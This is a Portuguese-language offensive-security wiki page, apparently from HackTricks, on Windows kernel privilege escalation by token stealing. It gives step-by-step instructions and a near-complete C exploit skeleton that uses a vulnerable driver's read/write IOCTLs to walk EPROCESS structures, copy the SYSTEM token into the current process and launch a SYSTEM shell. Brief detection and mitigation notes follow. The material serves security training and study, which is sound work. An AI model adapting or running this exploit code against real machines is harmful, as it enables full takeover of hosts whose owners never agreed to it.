# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Elevação de privilégio no kernel do Windows: roubo de token com leitura/gravação arbitrária no kernel

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Visão geral

Se um driver vulnerável expõe um IOCTL que fornece a um invasor primitivas de leitura e/ou gravação arbitrárias no kernel, muitas vezes é possível obter elevação para NT AUTHORITY\SYSTEM roubando um token de acesso SYSTEM. A técnica copia o ponteiro Token de um EPROCESS do processo SYSTEM para o EPROCESS do processo atual.<sup>[[2]](#references)</sup>

Por que funciona:
- Cada processo tem uma estrutura EPROCESS que contém, entre outros campos, um Token (na verdade, um EX_FAST_REF para um objeto de token).
- O processo SYSTEM (PID 4) possui um token com todos os privilégios habilitados.
- Substituir EPROCESS.Token do processo atual pelo ponteiro do token SYSTEM faz com que o processo atual seja executado imediatamente como SYSTEM.<sup>[[1]](#references)</sup>

> Os deslocamentos em EPROCESS variam entre as versões do Windows. Determine-os dinamicamente (símbolos) ou use constantes específicas da versão. Lembre-se também de que EPROCESS.Token é um EX_FAST_REF (os 3 bits menos significativos são flags da contagem de referências).

## <span class="translation-source-anchor" id="high-level-steps"></span>Etapas de alto nível

1) Localize a base de ntoskrnl.exe e resolva o endereço de PsInitialSystemProcess.
   - No modo de usuário, use NtQuerySystemInformation(SystemModuleInformation) ou EnumDeviceDrivers para obter as bases dos drivers carregados.
   - Adicione o deslocamento de PsInitialSystemProcess (obtido por símbolos/engenharia reversa) à base do kernel para obter seu endereço.
2) Leia o ponteiro em PsInitialSystemProcess → esse é um ponteiro do kernel para o EPROCESS do SYSTEM.
3) No EPROCESS do SYSTEM, leia os deslocamentos de UniqueProcessId e ActiveProcessLinks para percorrer a lista duplamente encadeada de estruturas EPROCESS (ActiveProcessLinks.Flink/Blink) até encontrar o EPROCESS cujo UniqueProcessId seja igual ao de GetCurrentProcessId(). Guarde ambos:
   - EPROCESS_SYSTEM (para SYSTEM)
   - EPROCESS_SELF (para o processo atual)
4) Leia o valor do token SYSTEM: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Zere os 3 bits menos significativos: Token_SYS_masked = Token_SYS & ~0xF (normalmente ~0xF ou ~0x7, dependendo da compilação; em x64, os 3 bits menos significativos são usados — máscara 0xFFFFFFFFFFFFFFF8).
5) Opção A (comum): preserve os 3 bits menos significativos do seu token atual e combine-os com o ponteiro do SYSTEM para manter consistente a contagem de referências incorporada.
   - Token_ME = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Grave Token_NEW de volta em (EPROCESS_SELF + TokenOffset) usando sua primitiva de gravação no kernel.
7) Seu processo atual agora é SYSTEM. Opcionalmente, inicie um novo cmd.exe ou powershell.exe para confirmar.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Pseudocódigo

Abaixo está um esqueleto que usa apenas dois IOCTLs de um driver vulnerável: um para leitura de 8 bytes do kernel e outro para escrita de 8 bytes no kernel. Substitua pela interface do seu driver.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Deslocamentos: use `dt nt!_EPROCESS` do WinDbg com os PDBs do alvo ou um carregador de símbolos em tempo de execução para obter os deslocamentos corretos. Não use valores fixos sem verificar.
- Máscara: no x64, o token é um EX_FAST_REF; os 3 bits inferiores são bits de contagem de referências. Manter os bits inferiores originais do seu token evita inconsistências imediatas na contagem de referências.
- Estabilidade: prefira elevar o processo atual; se você elevar um auxiliar de curta duração, poderá perder o SYSTEM quando ele sair.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Detecção e mitigação
- Carregar drivers de terceiros não assinados ou não confiáveis que expõem IOCTLs poderosos é a causa principal.
- A lista de bloqueio de drivers do kernel (HVCI/CI), o DeviceGuard e as regras de redução da superfície de ataque podem impedir o carregamento de drivers vulneráveis.
- O EDR pode monitorar sequências suspeitas de IOCTL que implementem leitura/gravação arbitrária, bem como trocas de token.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [HTB Reaper: vazamento por string de formato + estouro de buffer na pilha → ROP com VirtualAlloc (RCE) e roubo de token do kernel](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Desenvolvimento de exploits para o kernel do Windows (exemplos de roubo de token)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
